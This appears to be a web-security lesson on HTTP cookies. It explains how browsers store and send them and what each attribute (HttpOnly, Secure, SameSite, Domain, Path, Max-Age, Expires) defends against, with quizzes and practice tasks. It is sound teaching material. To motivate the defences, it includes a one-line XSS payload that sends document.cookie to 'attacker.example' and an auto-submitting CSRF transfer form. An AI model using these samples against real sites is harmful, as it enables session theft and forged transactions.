---
summary: A cookie is a small named value the browser stores for a site and sends back automatically on matching requests. This lesson teaches how the browser stores and selects cookies, and what each attribute — HttpOnly, Secure, SameSite, Domain, Path, Max-Age and Expires — controls and why it exists.
difficulty: intermediate
minutes: 55
objectives:
  - Explain how a cookie gives state to stateless HTTP and what the browser stores for each one
  - Predict which cookies a request carries from their Domain, Path, Secure and SameSite attributes
  - Choose HttpOnly, Secure and SameSite settings for a session cookie and justify each choice
  - Set, replace and delete cookies correctly using Max-Age, Expires, Domain and Path
  - Debug a cookie that is rejected or not sent by reasoning about its attributes
---

## Introduction

HTTP is **stateless**: every request stands alone, and nothing in the protocol links your second request to your first. Yet after you log in to a shop, the next page knows who you are. Something carries "this is the same user" between requests.

That something is usually a **cookie**: a small piece of named text that a server asks the browser to keep, and that the browser then attaches to later requests to the same site without any code being involved. The server sets it with a `Set-Cookie` response header; the browser returns it in a `Cookie` request header.

Cookies do three jobs. **Session management** keeps you logged in and remembers a basket. **Personalisation** remembers a language or theme. **Tracking** recognises a browser across visits and, with third-party cookies, across sites. The first job is why every web engineer must understand them; the third is why browsers keep restricting them.

Because the browser attaches cookies by itself, a cookie is also a security boundary. A session cookie *is* the user's identity as far as the server is concerned: whoever presents it is logged in. Almost every attribute in this lesson answers one question — under which conditions should the browser hand that identity over, and to whom? This lesson focuses on the model and the attributes; [[b3-cookies-http]] covers the HTTP side end to end, and [[b3-document-cookie]] covers reading and writing cookies from JavaScript.

## Before you start

- **HTTP requests and headers** — you should know that responses and requests carry headers. [[b3-cookie-headers]] shows the exact `Set-Cookie` and `Cookie` formats.
- **Origins and sites** — "same-site" means the same registrable domain (`shop.example` and `api.shop.example` are same-site); "same-origin" also requires the same scheme, host and port. See [[b3-same-site-vs-same-origin]].
- **HTTPS** — the `Secure` attribute depends on it. See [[b3-https-browser]].

## The intuition

Think of a cloakroom ticket. You hand in your coat and receive a numbered ticket; later you show the ticket and get the coat back. The attendant does not need to remember your face. A session cookie is that ticket: a random id the server maps to "user 42, logged in".

The attributes are the rules printed on the ticket. Valid until midnight (`Max-Age`). Valid only at this building (`Domain`) and only at the coat desk (`Path`). Only show it through a secure window (`Secure`). Keep it in an inside pocket where pickpockets — injected scripts — cannot reach it (`HttpOnly`). Do not present it when a stranger walks you to the desk (`SameSite`).

The analogy fails in one important place. You decide when to show a real ticket. The browser shows cookies **automatically**, including on requests that another site caused, such as a form on `evil.example` that posts to your bank. That automatic behaviour is what makes cookies convenient and what makes cross-site request forgery possible.

## What the browser stores

When a response contains

```http
Set-Cookie: sid=a3fWa9; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600
```

the browser parses the line and, if it passes the browser's checks, saves a record in its **cookie jar**. The record holds more than the name and value:

| Field | Comes from | Used for |
|---|---|---|
| name, value | `sid=a3fWa9` | Sent back in the `Cookie` header |
| domain, host-only flag | `Domain` attribute or the response host | Which hosts receive it |
| path | `Path` attribute or the request path | Which URLs receive it |
| expiry | `Max-Age` / `Expires` | When it is deleted |
| secure, httpOnly, sameSite | Flags | When and to whom it is sent, and whether scripts see it |
| creation time | Clock | Ordering and eviction |

A cookie's **identity** is the triple *(name, domain, path)*. Setting a cookie whose triple matches an existing one replaces it; a different path makes a second, separate cookie with the same name. This rule is behind most "I deleted the cookie but it is still there" bugs.

On each later request, the browser walks the jar, keeps the cookies that match the request (host, path, scheme, site context, not expired) and sends only their names and values:

```http
Cookie: sid=a3fWa9; theme=dark
```

The attributes are never sent back. The server cannot tell from the `Cookie` header what path, expiry or flags a cookie had; it only sees `name=value` pairs.

```mermaid title="A cookie-based login"
sequenceDiagram
  participant B as Browser
  participant S as shop.example
  B->>S: POST /login (credentials)
  S-->>B: 303, Set-Cookie sid=a3f; Secure; HttpOnly; SameSite=Lax
  B->>S: GET /account, Cookie sid=a3f
  S-->>B: 200 page for user 42
  B->>S: POST /logout, Cookie sid=a3f
  S-->>B: 303, Set-Cookie sid=; Max-Age=0
```

## Cookie Attributes {#b3-cookie-attributes}

**Cookie attributes** are the `; Name=value` or `; Flag` parts after the first `name=value` pair in a `Set-Cookie` header. They are instructions to the browser about how long to keep the cookie, which requests should carry it, and who may read it. The browser stores them alongside the cookie and applies them on every request; it never sends them back to the server.

There are seven attributes you will meet in practice, plus a newer one for partitioned third-party cookies:

| Attribute | Question it answers | Default when omitted |
|---|---|---|
| `Expires` / `Max-Age` | How long is it kept? | Session cookie: deleted when the browser session ends |
| `Domain` | Which hosts receive it? | Only the exact host that set it (host-only) |
| `Path` | Which URL paths receive it? | The directory of the request URL |
| `Secure` | Only over HTTPS? | Sent over HTTP too (but see below) |
| `HttpOnly` | Hidden from JavaScript? | Visible to `document.cookie` |
| `SameSite` | Sent on cross-site requests? | Varies by browser (Chrome treats it as `Lax`) |
| `Partitioned` | Stored per top-level site? | Not partitioned; see [[b3-third-party-cookies]] |

Attribute names are case-insensitive, and order does not matter. Unknown attributes are ignored, which is how new attributes could be added without breaking older browsers: an old browser ignores `Partitioned` and treats the cookie as a normal one.

Attributes group into three concerns, and keeping these groups in mind makes the list easier to remember:

1. **Lifetime** — `Max-Age` and `Expires`.
2. **Scope** — `Domain` and `Path`, which decide which URLs match.
3. **Protection** — `Secure`, `HttpOnly` and `SameSite`, which decide whether the cookie survives network attackers, script attackers and cross-site attackers.

Browsers also reject cookies outright in several cases, and when a cookie "does not get set" this is usually why. A `Domain` that is not the current host or one of its parents is rejected (`a.example` cannot set a cookie for `b.example`). A `Domain` that is a public suffix such as `com` or `co.uk` is rejected, so no site can set a cookie for every `.co.uk` site. A `Secure` cookie set from a plain `http://` page is rejected by current browsers. A `SameSite=None` cookie without `Secure` is rejected by Chrome, Edge and Firefox. In Chrome's DevTools, the Network panel's Cookies tab shows a warning icon with the exact reason for each blocked cookie.

### Cookie name prefixes

Two name prefixes make the browser enforce attributes for you, because a server cannot see a cookie's attributes in the `Cookie` header and so cannot check them itself:

- **`__Secure-`**: the cookie is accepted only if it has `Secure` and was set from an HTTPS page.
- **`__Host-`**: as above, plus `Path=/` and *no* `Domain` attribute. The cookie is therefore locked to one exact host.

```http
Set-Cookie: __Host-sid=a3fWa9; Path=/; Secure; HttpOnly; SameSite=Lax
```

When the server later reads a cookie named `__Host-sid`, it knows the cookie could only have been set by its own host over HTTPS. A sibling subdomain such as `blog.shop.example` cannot plant one, which defends against **cookie tossing** (an attacker on a sibling subdomain setting a cookie that the main site will trust). The full threat model is in [[b3-cookie-security-model]].

## HttpOnly {#b3-cookie-httponly}

**`HttpOnly`** is a flag that hides a cookie from JavaScript running in the page. The browser still stores the cookie and still attaches it to HTTP requests — including `fetch` and `XMLHttpRequest` calls — but `document.cookie` and the Cookie Store API act as if it does not exist, and a script cannot overwrite it either.

The reason is **cross-site scripting (XSS)**: if an attacker manages to run script in your page (see [[b3-xss]]), the first thing they want is the session cookie, because sending it to their own server lets them log in as the victim from anywhere. Without `HttpOnly` that theft is one line:

```js
// What injected attacker code does if sid is not HttpOnly
new Image().src = 'https://attacker.example/c?' + encodeURIComponent(document.cookie);
```

With `HttpOnly`, `document.cookie` simply does not include `sid`. Suppose the browser holds `sid` (HttpOnly) and `theme=dark` (not HttpOnly). Then in the page:

```js
console.log(document.cookie); // "theme=dark" — sid is invisible
```

This is a browser example; it was not run here, and the output describes the documented behaviour.

### What HttpOnly does not do

`HttpOnly` limits the *damage* of XSS; it does not prevent XSS. Injected script still runs in your origin and can call `fetch('/api/transfer', { method: 'POST', credentials: 'include' })`; the browser attaches the HttpOnly cookie to that request just as it would for your own code. The attacker cannot carry the cookie away and reuse it later, but while the page is open they can act as the user. That is still a serious breach, so XSS prevention ([[b3-xss-prevention]], [[b3-csp]]) remains necessary.

`HttpOnly` also does nothing against cross-site request forgery, because CSRF never needs to read the cookie; it relies on the browser sending it. That is `SameSite`'s job.

### When not to use it

Set `HttpOnly` on any cookie that carries authority: session ids, refresh tokens, remember-me tokens. Leave it off only for cookies that your own front-end code must read, such as a UI preference or the readable half of a double-submit CSRF token ([[b3-csrf-double-submit]]). A useful rule: if no client code reads it, make it HttpOnly.

A common mistake is to store an access token in `localStorage` "because the SPA needs it", which makes it readable by any XSS payload, then add an HttpOnly cookie for something less important. If the token is what grants access, it is the thing to protect.

## Secure {#b3-cookie-secure}

**`Secure`** is a flag that tells the browser to send the cookie only over encrypted connections — `https:` and `wss:` URLs. On a plain `http://` request the browser leaves the cookie out.

The threat is a **network attacker**: someone on the same café Wi-Fi, a compromised router, or an ISP that can read unencrypted traffic. Without `Secure`, a session cookie set over HTTPS is still sent on any `http://` request to the same host — for example when a user types `shop.example` and the first request goes out over HTTP before a redirect to HTTPS. The attacker reads the cookie from that one plaintext request and takes over the session.

Current browsers add two more rules around `Secure`:

- A page loaded over `http://` cannot set a cookie with `Secure` (the `Set-Cookie` is ignored). Otherwise an attacker who controls plaintext responses could plant secure cookies.
- A page loaded over `http://` cannot overwrite an existing `Secure` cookie of the same name, a rule from the "Leave Secure Cookies Alone" proposal now part of RFC 6265bis.

`localhost` is treated as a secure context in Chrome and Firefox, so `Secure` cookies work during local development on `http://localhost`. Safari has historically been stricter here; if a cookie works in one browser locally but not another, check this first.

`Secure` protects confidentiality in transit, not integrity on the user's machine. The value is still stored in plain text in the browser's profile and visible in DevTools. Pair `Secure` with **HTTP Strict Transport Security (HSTS)**, a response header that tells the browser to use HTTPS for the host from then on, so the plaintext first request does not happen at all.

Use `Secure` on every cookie of every site served over HTTPS — which today should be every site. It is required for `SameSite=None` and for the `__Secure-` and `__Host-` prefixes.

## SameSite (Strict / Lax / None) {#b3-cookie-samesite}

**`SameSite`** controls whether a cookie is sent on **cross-site** requests — requests whose target belongs to a different site from the page that started them. Its three values are `Strict`, `Lax` and `None`.

### Why it exists: CSRF

Imagine you are logged in to `bank.example`. You visit `evil.example`, which contains:

```html
<form action="https://bank.example/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

Before `SameSite`, the browser would attach your `bank.example` cookies to that POST, and the bank would see an authenticated transfer request. That is **cross-site request forgery (CSRF)**, covered fully in [[b3-csrf]]. The attacker never sees the cookie; they only need the browser to send it.

### "Site" is not "origin"

A **site** is the scheme plus the registrable domain — the domain just below a public suffix. `https://app.shop.example` and `https://api.shop.example` are the same site (`https://shop.example`), though they are different origins. `https://shop.example` and `https://evil.example` are different sites. So `SameSite` does not stop requests between your own subdomains; for that you need other defences. See [[b3-same-site-vs-same-origin]].

### The three values

| Value | Same-site requests | Cross-site top-level `GET` navigation (clicking a link) | Other cross-site requests (POST forms, iframes, images, `fetch`) |
|---|---|---|---|
| `Strict` | Sent | **Not sent** | Not sent |
| `Lax` | Sent | Sent | Not sent |
| `None` (requires `Secure`) | Sent | Sent | Sent |

**`Strict`** is the safest: the cookie only travels when the user is already on your site. The cost is felt by users. If someone clicks a link to `bank.example/account` from their email client's web page, the first request arrives without the `Strict` cookie, so they appear logged out until they navigate again inside the site. A common pattern is two cookies: a `Lax` one that lets the user see pages, and a `Strict` one required for dangerous actions.

**`Lax`** allows the cookie on top-level navigations with a "safe" method (`GET`, `HEAD`), so links into your site keep the user logged in, while cross-site POST forms, `fetch` calls, images and iframes go without it. That blocks the classic CSRF form above, provided your state-changing endpoints do not accept `GET`.

**`None`** sends the cookie in all contexts. It is for cookies that genuinely must work cross-site: an embedded widget, a payment iframe, single sign-on flows that `POST` back to your site. It must be combined with `Secure`, and in browsers that block or partition third-party cookies it may still not be sent (see [[b3-third-party-cookies]]).

### The default when SameSite is missing

Since Chrome 80 (February 2020), Chromium browsers treat a cookie without `SameSite` as `Lax`. To avoid breaking some login flows, Chrome made a temporary exception it calls "Lax+POST": a cookie *without* an explicit `SameSite` that is less than two minutes old is still sent on a top-level cross-site POST. Firefox and Safari did not ship Lax-by-default; they treat a missing `SameSite` as `None` for this purpose (while separately restricting third-party cookies). The practical conclusion: **always set `SameSite` explicitly**, so behaviour does not depend on the browser.

### What SameSite does not do

`SameSite` is defence in depth, not a complete CSRF solution. It does not protect against same-site attackers — a compromised `blog.shop.example` is same-site with `shop.example`. `Lax` permits cross-site top-level `GET`s, so a `GET` endpoint that changes state is still exploitable. For high-value actions, keep CSRF tokens or check the `Origin` header too ([[b3-csrf-samesite-defense]], [[b3-csrf-tokens]]).

## Domain & Path {#b3-cookie-domain-path}

**`Domain`** and **`Path`** decide which URLs a cookie is sent to. `Domain` picks the hosts; `Path` picks the URL paths on those hosts. Both must match for the cookie to be sent.

### Domain

If `Set-Cookie` has **no `Domain` attribute**, the cookie is **host-only**: it is sent only to the exact host that set it. A cookie set by `shop.example` without `Domain` goes to `shop.example` and not to `api.shop.example`.

If `Set-Cookie` has `Domain=shop.example`, the cookie is sent to `shop.example` **and every subdomain** of it: `api.shop.example`, `a.b.shop.example`. A leading dot (`Domain=.shop.example`) is ignored by modern browsers and means the same thing.

This is the counter-intuitive part: adding `Domain` makes a cookie **broader**, not narrower. The most restrictive choice is to leave `Domain` out. Add it only when you really want subdomains to share the cookie, such as a session shared between `www.` and `app.`.

A server may only set `Domain` to its own host or a parent of it, and never to a public suffix. `api.shop.example` may set `Domain=shop.example`, but not `Domain=other.example` and not `Domain=example` if `example` were a public suffix. The **Public Suffix List** is the list browsers use to know that `co.uk` or `github.io` are suffixes under which unrelated people register names.

### Path

`Path=/cart` sends the cookie to `/cart` and to paths below it, `/cart/items`, but not to `/cartoon` — path matching works on whole `/`-separated segments, not on string prefixes. If `Path` is omitted, the default is the "directory" of the URL that set the cookie: a response to `/account/login` produces `Path=/account`. That default surprises people, which is why most servers set `Path=/` explicitly.

`Path` is **not a security boundary**. A page at `/public` can embed an iframe of `/admin` on the same origin and read its `document.cookie`, because same-origin script can access everything in the origin. Use `Path` to reduce which requests carry a cookie, never to keep a secret from other parts of the same origin.

### Seeing the matching rules run

The program below implements the two matching rules on a small jar and checks three requests. It is a simplified model (it ignores expiry, `Secure` and `SameSite`), but domain and path matching work exactly as shown.

```js title="cookie-matching.js"
function domainMatches(host, cookie) {
  if (cookie.hostOnly) return host === cookie.domain;
  return host === cookie.domain || host.endsWith('.' + cookie.domain);
}

function pathMatches(reqPath, cookiePath) {
  if (reqPath === cookiePath) return true;
  if (!reqPath.startsWith(cookiePath)) return false;
  // "/cart" must match "/cart/items" but not "/cartoon"
  return cookiePath.endsWith('/') || reqPath[cookiePath.length] === '/';
}

const jar = [
  { name: 'sid', domain: 'shop.example', hostOnly: true, path: '/' },
  { name: 'lang', domain: 'shop.example', hostOnly: false, path: '/' },
  { name: 'cart', domain: 'shop.example', hostOnly: true, path: '/cart' },
];

for (const [host, path] of [
  ['shop.example', '/cart/items'],
  ['api.shop.example', '/cart'],
  ['shop.example', '/cartoon'],
]) {
  const sent = jar.filter(c => domainMatches(host, c) && pathMatches(path, c.path));
  console.log(host + path, '->', sent.map(c => c.name).join(', ') || '(none)');
}
```

```output
shop.example/cart/items -> sid, lang, cart
api.shop.example/cart -> lang
shop.example/cartoon -> sid, lang
```

`sid` and `cart` are host-only, so `api.shop.example` gets neither; `lang` was set with `Domain=shop.example` and reaches the subdomain. `/cartoon` shares the characters `/cart` but not the segment, so `cart` stays home.

### Deleting needs the same Domain and Path

Because identity is *(name, domain, path)*, deleting a cookie set with `Domain=shop.example; Path=/` requires `Set-Cookie: x=; Domain=shop.example; Path=/; Max-Age=0`. Leave out `Domain` and you target a different (host-only) cookie, and the original survives.

## Max-Age & Expires {#b3-cookie-max-age-expires}

**`Max-Age`** and **`Expires`** set how long the browser keeps a cookie. `Max-Age` is a number of seconds from now; `Expires` is an absolute date in HTTP date format.

```http
Set-Cookie: theme=dark; Path=/; Max-Age=2592000
Set-Cookie: theme=dark; Path=/; Expires=Wed, 23 Dec 2026 10:00:00 GMT
```

Both lines above keep the cookie for about 30 days if sent on 23 November 2026. If both attributes are present, **`Max-Age` wins**. `Max-Age` is generally preferable: it is relative, so a wrong clock on the user's machine does not shorten or lengthen it, whereas `Expires` is compared with the client's clock. `Expires` exists because it came first, and very old browsers (Internet Explorer 8 and earlier) did not understand `Max-Age`.

### Session and persistent cookies

A cookie with neither attribute is a **session cookie**: the browser deletes it when the "session" ends. That usually means quitting the browser, but browsers with "continue where you left off" restore session cookies along with the tabs, so a session cookie can live for weeks. Never rely on a session cookie to log a user out; expire the session on the server.

A cookie with `Max-Age` or `Expires` is a **persistent cookie** and is written to disk until it expires.

### Deleting a cookie

There is no "delete" header. To remove a cookie, set the same name, domain and path with `Max-Age=0` (or a negative number), or with an `Expires` date in the past:

```http
Set-Cookie: sid=; Path=/; Max-Age=0
```

The empty value is a convention; the expiry is what removes it.

### Browser caps

Servers cannot keep cookies forever. RFC 6265bis lets browsers cap lifetimes, and Chrome (since version 104) limits any cookie to **400 days**; a longer `Max-Age` is shortened to 400 days. Safari's Intelligent Tracking Prevention caps cookies created by `document.cookie` at **7 days**, and in some tracking-related cases cookies set by the server too. A "remember me for a year" design therefore needs the server to refresh the cookie on visits rather than rely on one long expiry.

### Expiry is not session expiry

The cookie's lifetime is a client-side hint. An attacker who stole the cookie value is not bound by `Max-Age`; they can keep sending it. The server must store its own expiry for each session, check it on every request, and invalidate sessions on logout and password change.

## How the browser decides what to send

Putting the attributes together, for each outgoing request the browser keeps a cookie only if all of these hold:

1. It has not expired.
2. The request host matches its domain (exact host, or a subdomain if `Domain` was set).
3. The request path matches its path.
4. If `Secure`, the request is HTTPS (or WSS).
5. Its `SameSite` rule allows the request's context (same-site, or a cross-site navigation for `Lax`, or anything for `None`).
6. The browser's third-party cookie policy allows it (see [[b3-third-party-cookies]]).

The surviving cookies are joined with `; ` in the `Cookie` header, with longer paths first and, among equal paths, older cookies first. For `fetch`, the `credentials` option also matters: cross-origin requests omit cookies unless `credentials: 'include'` is set and the server's CORS headers allow it ([[b3-fetch-credentials]], [[b3-cors-credentials]]).

## In real systems

A typical production session cookie looks like this:

```http
Set-Cookie: __Host-sid=8f2c...; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=1209600
```

Each part has a reason. The `__Host-` prefix forces `Secure`, `Path=/` and no `Domain`, so subdomains can neither read nor plant it. `HttpOnly` keeps it out of XSS payloads. `SameSite=Lax` blocks cross-site POSTs while keeping links working. `Max-Age` of 14 days is refreshed on activity, while the server tracks the real session expiry.

Frameworks expose the same attributes: Express's `res.cookie(name, value, { httpOnly, secure, sameSite, maxAge })` (note `maxAge` there is in **milliseconds**, converted to seconds in the header), Spring's `ResponseCookie`, Django's `SESSION_COOKIE_*` settings. Read the framework's defaults — several do not set `Secure` or `SameSite` unless asked.

## Common mistakes

> [!MISTAKE] Adding Domain to "lock the cookie to my site"
> `Domain=shop.example` widens the cookie to every subdomain. Omit `Domain` for the narrowest scope, or use the `__Host-` prefix to make the browser enforce it.

- **Deleting with different attributes.** `Max-Age=0` without the original `Path` or `Domain` creates or deletes a different cookie. Repeat the exact domain and path.
- **`SameSite=None` without `Secure`.** Chrome, Edge and Firefox reject the cookie entirely. Always pair them.
- **Relying on the default path.** A login handler at `/auth/login` that omits `Path` creates a cookie only sent under `/auth`. Set `Path=/`.
- **Treating `HttpOnly` as XSS protection.** It stops theft of the cookie, not actions taken with it.
- **State-changing `GET` endpoints.** `SameSite=Lax` sends cookies on cross-site top-level `GET`s, so `GET /delete?id=5` remains forgeable.

## Interview perspective

**"Walk me through securing a session cookie."** Name each attribute with the attack it stops: `Secure` against network sniffing, `HttpOnly` against XSS theft, `SameSite` against CSRF, no `Domain` (or `__Host-`) against subdomain leaks and cookie tossing, short `Max-Age` plus server-side expiry against long-lived stolen tokens. Strong answers also say what each does *not* cover.

**"Why might a cookie not be sent?"** Walk the checklist: expired, domain or path mismatch, `Secure` on HTTP, `SameSite` blocking a cross-site request, third-party cookie blocking, or `fetch` without `credentials: 'include'`.

**Follow-up: "Lax or Strict?"** `Lax` for the main session cookie, because `Strict` logs users out on every incoming link; `Strict` for a second cookie that guards sensitive actions.

```quiz
Q: A response to `https://shop.example/account/login` contains `Set-Cookie: sid=1; Secure; HttpOnly`. Which request carries the cookie?
- [ ] `https://api.shop.example/account` — subdomains always receive their parent's cookies
- [x] `https://shop.example/account/settings`
- [ ] `https://shop.example/cart`
- [ ] `http://shop.example/account`
> Without `Domain` the cookie is host-only, so `api.shop.example` is excluded. Without `Path` the default is the directory of `/account/login`, which is `/account`, so `/cart` is excluded and `/account/settings` matches. The `http://` request is excluded by `Secure`.
```

```quiz
Q: Which attribute stops a malicious page from making the browser send your session cookie with a cross-site POST form?
- [ ] `HttpOnly`
- [ ] `Secure`
- [x] `SameSite=Lax`
- [ ] `Path=/`
> CSRF does not need to read the cookie, so `HttpOnly` is irrelevant, and `Secure` only concerns encryption. `SameSite=Lax` withholds the cookie on cross-site requests other than top-level GET navigations.
```

```quiz
Q: The server sends `Set-Cookie: t=1; Max-Age=60; Expires=Thu, 01 Jan 2037 00:00:00 GMT`. How long is the cookie kept?
- [x] About 60 seconds
- [ ] Until 2037
- [ ] Until the browser closes
- [ ] It is rejected because the attributes conflict
> When both are present, `Max-Age` takes precedence over `Expires`.
```

## Practice

1. Write the `Set-Cookie` header for a theme preference that front-end code must read, lasts 180 days, and is sent only to the exact host.
2. A login on `app.example.com` should keep users logged in on `www.example.com`. Which attribute do you need, and what new risk does it introduce?
3. A user reports being logged out after clicking a link from a partner site. Which attribute is the likely cause and what would you change?
4. Your logout handler sends `Set-Cookie: sid=; Max-Age=0` but the cookie persists. List two reasons.

## Quick revision {#quick-revision}

- Server sets with `Set-Cookie`; browser returns matching cookies in `Cookie` as `name=value` pairs only.
- Identity = (name, domain, path); same triple replaces, different path creates another cookie.
- No `Domain` = host-only (narrowest). `Domain=x` = x and all subdomains. Public suffixes rejected.
- `Path` matches whole segments; default is the request URL's directory; not a security boundary.
- `Max-Age` (seconds, relative) beats `Expires` (absolute date). Neither = session cookie. Delete with `Max-Age=0` and the same domain and path. Chrome caps at 400 days.
- `Secure`: HTTPS only; cannot be set from HTTP pages. `HttpOnly`: hidden from JavaScript, still sent.
- `SameSite`: `Strict` (same-site only), `Lax` (plus top-level GET navigations), `None` (everywhere, needs `Secure`). Chrome defaults to `Lax`.
- `__Secure-` requires `Secure`; `__Host-` also requires `Path=/` and no `Domain`.

## Key takeaways {#key-takeaways}

- Cookies are sent automatically, so they act as credentials; their attributes decide when that happens.
- Each protection attribute targets one attacker: `Secure` the network, `HttpOnly` injected scripts, `SameSite` cross-site pages.
- Leaving `Domain` out is narrower than setting it; `__Host-` makes that narrowness enforceable.
- To replace or delete a cookie, match its name, domain and path exactly.
- Always set `SameSite` explicitly; browser defaults differ.
- Cookie expiry is a client hint; real session expiry lives on the server.
